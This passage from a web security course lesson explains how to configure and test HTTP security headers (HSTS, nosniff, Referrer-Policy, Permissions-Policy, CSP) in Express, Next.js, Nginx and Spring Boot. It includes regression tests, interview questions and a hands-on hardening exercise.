<p><strong>Avoid duplicate headers across Express and Nginx:</strong> pick <strong>Scenario A</strong> if Express owns all security headers (Nginx only terminates TLS and proxies), OR pick <strong>Scenario B</strong> if you also include the Nginx snippet below so Nginx and Helmet never emit the same header twice.</p>
<pre><code class="language-javascript"><span class="tok-comment">// Scenario A — Express owns all security headers (Nginx does NOT add security headers)</span>
import express from 'express';
import helmet from 'helmet';

const app = express();
app.disable('x-powered-by');
app.set('trust proxy', 1); <span class="tok-comment">// behind 1 Nginx reverse proxy</span>

app.use(helmet({
  hsts: process.env.NODE_ENV === 'production'
    ? { maxAge: 31536000, includeSubDomains: true, preload: false }
    : false, <span class="tok-comment">// enable HSTS only in production (avoids locking localhost:* if dev uses HTTPS)</span>
  referrerPolicy: { policy: 'strict-origin-when-cross-origin' },
  xFrameOptions: { action: 'deny' }, <span class="tok-comment">// Helmet v7/v8 name (legacy alias: frameguard)</span>
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));

app.use((_req, res, next) =&gt; {
  res.setHeader('Permissions-Policy', 'camera=(), microphone=(), geolocation=(), payment=(), usb=()');
  next();
});

<span class="tok-comment">// Tighten private API and password-reset routes</span>
app.use('/api', (_req, res, next) =&gt; {
  res.setHeader('Cache-Control', 'no-store');
  res.setHeader('Content-Security-Policy', "default-src 'none'; frame-ancestors 'none'");
  next();
});
app.use('/reset-password', (_req, res, next) =&gt; {
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Cache-Control', 'no-store');
  next();
});</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// Scenario B — Express behind the Nginx snippet below (turn off headers Nginx already sends!)</span>
app.use(helmet({
  hsts: false,                <span class="tok-comment">// set by Nginx security-headers.conf</span>
  xContentTypeOptions: false, <span class="tok-comment">// set by Nginx security-headers.conf</span>
  referrerPolicy: false,      <span class="tok-comment">// set by Nginx (or remove from Nginx if you vary it per route in Express)</span>
  xFrameOptions: { action: 'deny' },
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));
<span class="tok-comment">// Also omit the Express Permissions-Policy middleware above when Nginx already sets Permissions-Policy!</span></code></pre>

<h4>Next.js (<code>next.config.mjs</code>)</h4>
<p>For Next.js frontend routes, attach static security headers in <code>next.config.mjs</code> (use Next.js <code>middleware.ts</code> when you need dynamic per-request CSP nonces from <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// next.config.mjs (illustrative; same behavior as Demo 2)</span>
const isProd = process.env.NODE_ENV === 'production';

const securityHeaders = [
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
  { key: 'X-Frame-Options', value: 'DENY' },
  { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=(), payment=(), usb=()' },
  { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
  { key: 'X-XSS-Protection', value: '0' },
  ...(isProd ? [{ key: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains' }] : []),
];

export default {
  poweredByHeader: false, <span class="tok-comment">// removes X-Powered-By: Next.js</span>
  async headers() {
    return [{ source: '/(.*)', headers: securityHeaders }];
  },
};</code></pre>

<h4>Nginx reverse proxy on VPS (with <code>always</code> and <code>server_tokens off</code>)</h4>
<p>Notice three practical details below: <code>server_tokens off;</code> strips the exact Nginx version string from both the <code>Server</code> header and default error pages, the <code>always</code> keyword guarantees headers still appear on <code>4xx</code> and <code>5xx</code> responses, and the standalone <code>http2 on;</code> directive requires <strong>Nginx ≥1.25.1</strong> (on older packages such as <code>nginx/1.24.0</code> on Ubuntu 24.04 or <code>1.18</code> on Ubuntu 22.04, combine them as <code>listen 443 ssl http2;</code> to avoid an <code>unknown directive</code> error):</p>
<pre><code class="language-text"><span class="tok-comment"># /etc/nginx/conf.d/labflow.conf (illustrative; same behavior as Demo 2)</span>
server {
    listen 80;
    server_name app.labflow.vn;
    return 301 https://$host$request_uri;
}

server {
    listen 443 ssl;
    http2 on; # Nginx ≥1.25.1; on older Nginx (e.g. Ubuntu 24.04 nginx/1.24.0), use: listen 443 ssl http2;
    server_name app.labflow.vn;
    server_tokens off;

    # Put shared headers in one include file so location blocks never drop them
    include /etc/nginx/snippets/security-headers.conf;

    location / {
        proxy_pass http://127.0.0.1:3000;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_hide_header X-Powered-By;
    }
}

<span class="tok-comment"># /etc/nginx/snippets/security-headers.conf</span>
<span class="tok-comment"># When using this snippet in Nginx, pair it with Scenario B in Express Helmet above (hsts: false, xContentTypeOptions: false, referrerPolicy: false) so headers are never duplicated!</span>
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=(), usb=()" always;</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Nginx <code>add_header</code> inheritance silently wipes your security headers, and omitting <code>always</code> drops them on 404/500 pages!</strong> In Nginx, if you put <code>add_header Strict-Transport-Security ...</code> in the <code>server { }</code> block and later write <em>even one</em> <code>add_header Cache-Control "public, max-age=86400";</code> inside a <code>location /static/ { }</code> block, Nginx <strong>discards ALL parent <code>add_header</code> directives</strong> in that <code>location</code>! Always keep shared security headers in a snippet file and <code>include</code> it inside any <code>location</code> that declares its own <code>add_header</code>. And never forget <code>always</code> — without it, Nginx only attaches headers to 200/201/204/206/301/302/303/304/307/308 and strips them from <code>400</code>, <code>401</code>, <code>403</code>, <code>404</code>, and <code>500</code>! Finally, avoid setting the exact same header in BOTH Nginx and Express with different values — browsers can receive duplicate headers and combine or misinterpret them.</p></div>

<h4>Over in Spring Boot (Java — Spring Security 6 / Spring Boot 3)</h4>
<p>Good news when you work on Java/Spring Boot projects during OJT: <strong>Spring Security 6 turns on strong defaults automatically</strong> — <code>X-Content-Type-Options: nosniff</code>, <code>X-Frame-Options: DENY</code>, <code>Cache-Control: no-cache, no-store, max-age=0, must-revalidate</code>, <code>X-XSS-Protection: 0</code>, and <code>Strict-Transport-Security: max-age=31536000 ; includeSubDomains</code> whenever the request arrives over HTTPS! You still configure <code>Referrer-Policy</code>, <code>Content-Security-Policy</code>, and <code>Permissions-Policy</code> explicitly inside your <code>SecurityFilterChain</code> bean.</p>
<p><strong>Reading Spring Security 6&#39;s Java DSL (if you are coming from JavaScript/TypeScript):</strong></p>
<ul>
  <li><strong>Lambda arrows (<code>headers -&gt; ...</code>, <code>hsts -&gt; ...</code>):</strong> Java&#39;s equivalent of JS arrow functions (<code>(hsts) =&gt; ...</code>). Spring Security 6 passes a nested config builder into each lambda so every header&#39;s options stay scoped inside its own block (replacing the deprecated <code>.and()</code> style from Spring Security 5).</li>
  <li><strong><code>Customizer.withDefaults()</code>:</strong> Shorthand telling Spring Security "enable this header using its built-in secure default without writing an empty lambda" — here <code>.contentTypeOptions(Customizer.withDefaults())</code> turns on <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>Typed header builders (<code>.frameOptions(...)</code>, <code>.referrerPolicy(...)</code>, <code>.contentSecurityPolicy(...)</code>):</strong> Use compile-time methods and enums (such as <code>ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN</code>) so typos are caught by the Java compiler before deploy.</li>
  <li><strong><code>new StaticHeadersWriter(name, value)</code>:</strong> Attaches any fixed HTTP header name and value to every response — ideal for headers without a dedicated DSL method across all Spring Security 6.x releases, such as <code>Permissions-Policy</code> and <code>Cross-Origin-Opener-Policy</code>.</li>
</ul>
<pre><code class="language-java"><span class="tok-comment">// SecurityHeadersConfig.java — Spring Boot 3 / Spring Security 6 (illustrative; same behavior as Demo 2)</span>
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.Customizer;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.security.web.header.writers.ReferrerPolicyHeaderWriter.ReferrerPolicy;
import org.springframework.security.web.header.writers.StaticHeadersWriter;

@Configuration
public class SecurityHeadersConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        // Keep your authorizeHttpRequests(...) and auth rules in this same chain
        http.headers(headers -&gt; headers
            .contentTypeOptions(Customizer.withDefaults()) // X-Content-Type-Options: nosniff
            .frameOptions(frame -&gt; frame.deny())           // X-Frame-Options: DENY
            .httpStrictTransportSecurity(hsts -&gt; hsts
                .includeSubDomains(true)
                .maxAgeInSeconds(31536000))
            .referrerPolicy(ref -&gt; ref
                .policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
            .contentSecurityPolicy(csp -&gt; csp
                .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'"))
            .addHeaderWriter(new StaticHeadersWriter(
                "Permissions-Policy", "camera=(), microphone=(), geolocation=(), payment=(), usb=()"))
            .addHeaderWriter(new StaticHeadersWriter(
                "Cross-Origin-Opener-Policy", "same-origin"))
        );
        return http.build();
    }
}</code></pre>
<p><strong>VPS production tip for Spring Boot behind Nginx:</strong> because Nginx terminates TLS and forwards plain HTTP to Spring Boot on <code>127.0.0.1:8080</code>, add <code>server.forward-headers-strategy=framework</code> in <code>application.properties</code> (with Nginx sending <code>X-Forwarded-Proto $scheme</code>). Otherwise <code>request.isSecure()</code> returns <code>false</code> and Spring Security silently skips sending <code>Strict-Transport-Security</code>.</p>

<h3>7. Attacker&#39;s lens: historical precedent, a real student-project lesson, advanced variants, and Chapter 5 map</h3>
<p><strong>Real-world history — why HSTS was invented:</strong> At <strong>Black Hat DC in February 2009</strong>, security researcher <strong>Moxie Marlinspike</strong> unveiled <strong>sslstrip</strong>, demonstrating live how trivially an attacker on shared Wi-Fi could intercept the initial unencrypted <code>http://</code> request (or rewrite <code>https://</code> links inside an HTTP response into <code>http://</code>), quietly holding the victim on plain HTTP while forwarding HTTPS to the real bank or webmail server. Users saw no certificate warning at all — only the missing padlock icon that most people never noticed. That exact attack drove the creation of <strong>RFC 6797 (HTTP Strict Transport Security)</strong>, standardized by the IETF in <strong>November 2012</strong>, and later the browser HSTS Preload List.</p>

<div class="note-ct"><strong>Real student-project lesson (recorded 14/11/2026 during an Object Storage lab audit, not exploited in production):</strong> In a real production student project, two presigned-upload flows signed whatever <code>Content-Type</code> the client declared without running it through a shared allowlist check, allowing active HTML/SVG/JS files to be uploaded onto the shared media bucket. The primary fix validates file types server-side and downgrades risky uploads to <code>application/octet-stream</code> (which already instructs modern browsers to download rather than render the file, ideally paired with <code>Content-Disposition: attachment</code>) — and <code>X-Content-Type-Options: nosniff</code> serves as a <strong>defense-in-depth fallback layer</strong> on the browser side against lenient/legacy clients or unintended cross-type inclusion via <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code>. Never treat <code>nosniff</code> alone as a substitute for server-side upload validation.</div>

<p><strong>Four advanced variants &amp; edge cases interviewers love to probe:</strong></p>
<ol>
  <li><strong>TOFU (Trust On First Use) window:</strong> Even with <code>max-age=31536000</code>, a brand-new browser visiting <code>http://yourdomain.com</code> for the very first time has no cached HSTS rule yet. Only joining the browser <strong>HSTS Preload List</strong> (or users entering <code>https://</code> directly / HTTPS-First browser mode) closes that first-visit gap.</li>
  <li><strong>MIME Polyglot uploads:</strong> Attackers craft files whose header bytes look like a valid image or plain text while embedded bytes contain HTML/JS. Blocking them requires <em>defense in depth</em>: validate magic bytes on upload (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>), serve user uploads from an isolated sandbox domain or with <code>Content-Disposition: attachment</code>, set accurate <code>Content-Type</code>, AND send <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>Referer leakage via subresources (not just clicked links!):</strong> Many developers think <code>Referer</code> is only sent when a user clicks an <code>&lt;a href&gt;</code> tag. Wrong — browsers also attach <code>Referer</code> when your page loads an external <code>&lt;img&gt;</code>, <code>&lt;script&gt;</code>, stylesheet, or font! A single third-party logo or analytics pixel on <code>/reset-password?token=...</code> leaks the token immediately if <code>Referrer-Policy</code> is loose.</li>
  <li><strong>Cross-Origin Isolation (<code>COOP</code> + <code>COEP</code>) and side-channel attacks:</strong> High-security apps (or apps needing <code>SharedArrayBuffer</code>) pair <code>Cross-Origin-Opener-Policy: same-origin</code> with <code>Cross-Origin-Embedder-Policy: require-corp</code> so the browser isolates the page into its own OS process, protecting secrets in memory from Spectre-class side channels.</li>
</ol>

<p><strong>How Chapter 5 fits together before you enter the Lab:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF &amp; SameSite</a></div><div class="lz-nsub">Stops forged cross-site state-changing requests with <code>SameSite=Lax</code>, <code>Sec-Fetch-Site</code>, and CSRF tokens.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">CORS misconfigurations</a></div><div class="lz-nsub">Prevents cross-origin scripts from reading private API responses via exact Origin allowlists and <code>Vary: Origin</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking &amp; framing</a></div><div class="lz-nsub">Blocks invisible iframe overlays with <code>CSP: frame-ancestors</code> and <code>X-Frame-Options</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle">Security headers checklist (this lesson)</div><div class="lz-nsub">Completes browser defense with HSTS, <code>nosniff</code>, <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>COOP/CORP</code>, <code>Cache-Control</code>, and <code>curl</code> verification.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.5</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-5-lab">Chapter 5 Lab &amp; Project Milestone 5</a></div><div class="lz-nsub">Combine all four Chapter 5 defenses on a single app and apply them to your capstone project.</div></div></div>
</div>

<h3>8. Lock it down with automated regression tests so headers never silently regress</h3>
<p>Headers disappear in production for mundane reasons: someone adds a new Express sub-router mounted before <code>helmet()</code>, someone adds a <code>location /api/</code> block in Nginx without re-including the header snippet, or someone disables headers while debugging CORS and forgets to turn them back on. Run <strong>Demo 4</strong> (<code>chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code>) with Node&#39;s built-in test runner to enforce all 7 invariants automatically on every commit:</p>
<pre><code class="language-bash">node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/04-test-hoi-quy-header.mjs (excerpt)</span>
test('1. HSTS enforces max-age &gt;= 1 year + includeSubDomains on HTTPS and stays off on HTTP dev', () =&gt; {
  const httpsRes = handleHardenedLabFlow({ path: '/dashboard', isHttps: true });
  assert.match(httpsRes.headers['Strict-Transport-Security'], /max-age=31536000/);
  assert.match(httpsRes.headers['Strict-Transport-Security'], /includeSubDomains/);

  const httpDevRes = handleHardenedLabFlow({ path: '/dashboard', isHttps: false });
  assert.equal(httpDevRes.headers['Strict-Transport-Security'], undefined);
});

test('2. X-Content-Type-Options: nosniff appears on HTML, JSON API, and 404 error responses', () =&gt; {
  for (const path of ['/dashboard', '/api/bookings', '/khong-ton-tai']) {
    const res = handleHardenedLabFlow({ path, isHttps: true });
    assert.equal(res.headers['X-Content-Type-Options'], 'nosniff');
  }
});</code></pre>
<div class="out">✔ 1. HSTS bật max-age &gt;= 1 năm + includeSubDomains trên HTTPS và tắt trên HTTP dev (1.051167ms)
✔ 2. X-Content-Type-Options: nosniff xuất hiện trên HTML, JSON API và cả trang lỗi 404 (0.111625ms)
✔ 3. Referrer-Policy chặt theo ngữ cảnh: strict-origin-when-cross-origin và no-referrer cho /reset-password (0.069875ms)
✔ 4. Permissions-Policy vô hiệu hoá camera, microphone và geolocation mặc định (0.102833ms)
✔ 5. Không bật X-XSS-Protection: 1; mode=block và không rò X-Powered-By hay phiên bản Server (0.066209ms)
✔ 6. Tuyến riêng tư (/dashboard, /api/bookings) buộc Cache-Control: no-store (0.068541ms)
✔ 7. Bộ audit chấm FAIL bản lỗ hổng và PASS 10/10 cho cả 200 lẫn 404 sau khi vá (0.4675ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 64.490208</div>

<h3>9. How engineering teams do this at work</h3>
<p>In real engineering teams, security headers are treated as <strong>infrastructure contracts</strong> rather than afterthoughts:</p>
<ul>
  <li><strong>Single source of truth per header:</strong> Decide in writing which headers belong to the reverse proxy/CDN (Nginx/Cloudflare: TLS, HSTS, <code>server_tokens off</code>) and which belong to the app (Express Helmet / Next.js / Spring Security: CSP nonces, route-specific <code>Referrer-Policy</code>, <code>Cache-Control: no-store</code>). Never duplicate conflicting headers at two layers.</li>
  <li><strong>Automated smoke check after every deploy:</strong> CI runs a post-deploy header check (via <code>curl</code> or a Node script like Demo 3) against staging and production on <em>three</em> classes of routes: an HTML page (<code>200</code>), a private JSON API (<code>200</code>/<code>401</code>), and a missing path (<code>404</code>), plus an HTTP-to-HTTPS redirect test (<code>curl -sIL</code>). You will see how OWASP ZAP also automates header scanning in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a> and how headers fit into a full app review in <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1</a>.</li>
</ul>

<p><strong>Fixes that LOOK safe — vs. the right way:</strong></p>
<table>
  <thead>
    <tr>
      <th>Fix many developers think is enough (NOT sufficient)</th>
      <th>Why it still fails</th>
      <th>The right engineering fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Only adding a <code>301</code> HTTP -&gt; HTTPS redirect in Nginx</td>
      <td>The first plain HTTP request still travels over Wi-Fi and can be intercepted by SSL stripping before the <code>301</code> arrives</td>
      <td>Pair the <code>301</code> redirect with staged <strong>HSTS</strong> (<code>Strict-Transport-Security: max-age=31536000; includeSubDomains</code>)</td>
    </tr>
    <tr>
      <td>Adding <code>X-Content-Type-Options: nosniff</code> while serving uploads with <code>Content-Type: text/html</code></td>
      <td><code>nosniff</code> tells the browser to trust your <code>Content-Type</code> — so if you label an upload as HTML, it still runs as HTML!</td>
      <td>Validate upload types server-side, downgrade risky files to <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code>, AND send <code>nosniff</code></td>
    </tr>
    <tr>
      <td>Setting <code>X-XSS-Protection: 1; mode=block</code> from a 2017 blog post</td>
      <td>Removed from modern browsers and historically abused for XS-Leaks</td>
      <td>Set <code>X-XSS-Protection: 0</code> (or omit) and enforce a real <code>Content-Security-Policy</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>)</td>
    </tr>
    <tr>
      <td>Putting <code>add_header</code> in Nginx <code>server {}</code> without <code>always</code> or without re-including in <code>location {}</code></td>
      <td><code>404</code>/<code>500</code> error responses and any <code>location</code> with its own <code>add_header</code> lose every security header silently</td>
      <td>Use <code>always</code> on every <code>add_header</code>, put shared headers in a snippet file, and <code>include</code> it in any <code>location</code> that adds headers</td>
    </tr>
    <tr>
      <td>Relying only on <code>curl -I</code> (<code>HEAD</code>) on a single <code>/</code> route</td>
      <td>API routes, error pages, or <code>GET</code>-only endpoints may return different headers than <code>HEAD /</code></td>
      <td>Check with <code>curl -s -D - -o /dev/null</code> on HTML, JSON API, <code>404</code>, and <code>curl -sIL</code> on <code>http://</code></td>
    </tr>
  </tbody>
</table>

<h3>10. What interviewers will ask</h3>
<ol>
  <li><strong>"We already redirect all HTTP traffic to HTTPS with a 301 in Nginx. Why does our security audit still flag missing HSTS?"</strong><br>
  <em>Concise answer:</em> A <code>301</code> redirect only fires <em>after</em> the browser sends an unencrypted HTTP request over the network — leaving a window for SSL stripping on public Wi-Fi. HSTS tells the browser to remember the rule and upgrade <code>http://</code> to <code>https://</code> locally before any packet leaves the device, and it blocks users from clicking past invalid TLS certificate warnings. I would roll it out safely starting with <code>max-age=300</code>, audit all subdomains before adding <code>includeSubDomains</code>, scale to 1 year, and only consider <code>preload</code> once HTTPS is permanent across every subdomain.</li>
  <li><strong>"What does <code>X-Content-Type-Options: nosniff</code> actually prevent, and when is it NOT enough?"</strong><br>
  <em>Concise answer:</em> It stops browsers from MIME-sniffing response bytes when <code>Content-Type</code> is missing or ambiguous (or on legacy browsers), and on modern browsers it blocks <code>&lt;script&gt;</code>/<code>&lt;link rel="stylesheet"&gt;</code> tags from executing non-JS/non-CSS responses (such as <code>&lt;script src="/api/data.json"&gt;</code>). For untrusted uploads, it is a defense-in-depth fallback layer, not a standalone fix — if the server sends <code>Content-Type: text/html</code> or <code>image/svg+xml</code>, <code>nosniff</code> still renders it, so the server must also validate file types, downgrade risky files to <code>application/octet-stream</code>, and add <code>Content-Disposition: attachment</code>.</li>
  <li><strong>"Which <code>Referrer-Policy</code> would you choose as default for a SaaS app, and what would you change for a password-reset page?"</strong><br>
  <em>Concise answer:</em> <code>strict-origin-when-cross-origin</code> as the app-wide default: same-origin requests keep full URLs, cross-origin HTTPS requests send only the origin (stripping paths and query strings), and HTTPS-to-HTTP downgrades send nothing. For a password-reset or secret-token page, I would tighten it to <code>no-referrer</code> (and avoid keeping tokens in the URL query string after initial receipt) so even external images or links cannot leak sensitive parameters.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <p><strong>Task — Harden the misconfigured <code>/api/export-receipt</code> route in LabFlow and lock it with Test #8:</strong> Open <code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code> and locate the <code>// TODO (Practice)</code> block inside <code>handleHardenedLabFlow</code> for <code>GET /api/export-receipt</code>. Right now, that route leaks <code>X-Powered-By: Express 4.18.2</code>, sends <code>Referrer-Policy: unsafe-url</code>, and is missing <code>nosniff</code>, <code>Cache-Control: no-store</code>, HSTS, CSP, and <code>Permissions-Policy</code>!</p>
  <ol>
    <li>Run <code>node chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code>, <code>node chay/sec-5-4-header/02-checklist-header-chuan.mjs</code>, and <code>node chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code> on your machine and read every line of output. (Optional live bonus: run <code>node chay/sec-5-4-header/05-server-kiem-bang-curl.mjs</code> in one terminal and inspect <code>/vulnerable/dashboard</code> vs <code>/hardened/dashboard</code> using <code>curl -sI</code> in a second terminal!)</li>
    <li>In <code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code>, fix the <code>GET /api/export-receipt</code> branch inside <code>handleHardenedLabFlow</code> so it uses <code>buildHardenedHeaders</code> with <code>isHttps</code>, <code>contentType: 'application/json; charset=utf-8'</code>, <code>isApi: true</code>, <code>isPrivate: true</code>, and <code>strictNoReferrer: true</code> (since financial receipts should never leak referrers):
<pre><code class="language-javascript">if (method === 'GET' &amp;&amp; path === '/api/export-receipt') {
  return {
    status: 200,
    statusText: 'OK',
    headers: buildHardenedHeaders({
      isHttps,
      contentType: 'application/json; charset=utf-8',
      isApi: true,
      isPrivate: true,
      strictNoReferrer: true,
    }),
    body: JSON.stringify({ receiptId: 'RC-2026-009', amountVnd: 150000 }),
  };
}</code></pre>
    </li>
    <li>Open <code>chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> and add Test #8 verifying that <code>handleHardenedLabFlow({ path: '/api/export-receipt', isHttps: true })</code> sets <code>Referrer-Policy: no-referrer</code>, <code>X-Content-Type-Options: nosniff</code>, <code>Cache-Control: no-store</code>, has no <code>X-Powered-By</code>, and scores <code>10/10</code> (<code>passed === true</code>) in <code>auditSecurityHeaders</code>.</li>
    <li>Run <code>node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> to confirm all 8 tests pass.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-5-4-header/04-test-hoi-quy-header.mjs</code> prints <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, and you can explain in one sentence why <code>curl -s -D - -o /dev/null</code> catches header bugs that <code>curl -sI</code> can miss.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">HSTS / <code>Strict-Transport-Security</code></span><span class="v">HTTP response header instructing the browser to automatically upgrade all requests to HTTPS locally for <code>max-age</code> seconds and block certificate click-throughs.</span></div>
  <div class="kv"><span class="k">SSL Stripping (HTTP downgrade)</span><span class="v">Man-in-the-middle attack intercepting the first unencrypted HTTP request to keep a victim on HTTP while talking HTTPS to the real server.</span></div>
  <div class="kv"><span class="k">HSTS Preload List</span><span class="v">List of HTTPS-only domains compiled directly into major browsers to close the Trust On First Use (TOFU) first-visit window.</span></div>
  <div class="kv"><span class="k">MIME Sniffing &amp; <code>nosniff</code></span><span class="v">Browser guessing a file&#39;s type from raw bytes; <code>X-Content-Type-Options: nosniff</code> disables guessing and enforces strict <code>Content-Type</code> compliance.</span></div>
  <div class="kv"><span class="k"><code>Referrer-Policy</code></span><span class="v">Response header controlling how much of the current page&#39;s URL is sent in the outgoing <code>Referer</code> request header on navigations and subresources.</span></div>
  <div class="kv"><span class="k"><code>Permissions-Policy</code></span><span class="v">Response header disabling or scoping sensitive browser APIs like camera, microphone, geolocation, and USB.</span></div>
  <div class="kv"><span class="k"><code>COOP</code> / <code>CORP</code></span><span class="v">Cross-Origin Opener/Resource Policy headers isolating browser windows and blocking unauthorized cross-origin resource embedding.</span></div>
  <div class="kv"><span class="k"><code>Cache-Control: no-store</code></span><span class="v">Directive preventing browsers and shared proxies from storing sensitive authenticated pages or API responses on disk.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>HTTP security response headers activate built-in browser defenses at near-zero runtime cost; missing or misconfigured headers sit squarely under <strong>A02:2025 Security Misconfiguration</strong> (CWE-693) and <strong>A04:2025 Cryptographic Failures</strong> (CWE-319).</li>
  <li>A <code>301</code> HTTP-to-HTTPS redirect alone cannot stop SSL stripping on public Wi-Fi — enable <strong>HSTS</strong> in stages (<code>max-age=300</code> -&gt; audit subdomains -&gt; <code>max-age=31536000; includeSubDomains</code> -&gt; <code>preload</code> only when permanent) and only over valid HTTPS.</li>
  <li>Send <code>X-Content-Type-Options: nosniff</code> on every response (HTML, JSON, static assets, and 404/500 errors) paired with accurate <code>Content-Type</code> headers so uploaded files cannot be sniffed into executable XSS.</li>
  <li>Use <code>Referrer-Policy: strict-origin-when-cross-origin</code> as your app-wide default, tighten sensitive token/admin routes to <code>no-referrer</code>, and avoid placing secrets in URL query strings.</li>
  <li>Complete your checklist with <code>Permissions-Policy</code>, <code>CSP</code> + <code>X-Frame-Options</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code> on private routes, <code>X-XSS-Protection: 0</code> (never <code>1; mode=block</code>), and remove version-leaking <code>X-Powered-By</code>/<code>Server</code> banners.</li>
  <li>Always verify real wire headers with <code>curl -sI</code>, <code>curl -s -D - -o /dev/null</code>, and <code>curl -sIL</code> (watching for Nginx&#39;s <code>always</code> and <code>location</code> inheritance traps), then lock the whole checklist into automated CI regression tests.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">The authoritative OWASP checklist of recommended security headers, safe values, and deprecated headers to remove.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6797" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6797 — HTTP Strict Transport Security (HSTS)</span><span class="lc-sub">The official protocol specification defining HSTS max-age, includeSubDomains, HTTPS-only parsing, and TLS error handling.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Strict-Transport-Security</span><span class="lc-sub">Clear browser reference for HSTS directives, staged rollout tips, and HSTS preload requirements.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — X-Content-Type-Options</span><span class="lc-sub">Exact browser behavior of nosniff for scripts, stylesheets, and MIME-sniffing prevention.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Referrer-Policy</span><span class="lc-sub">Complete matrix of every Referrer-Policy value across same-origin, cross-origin, and HTTPS-to-HTTP transitions.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/693.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
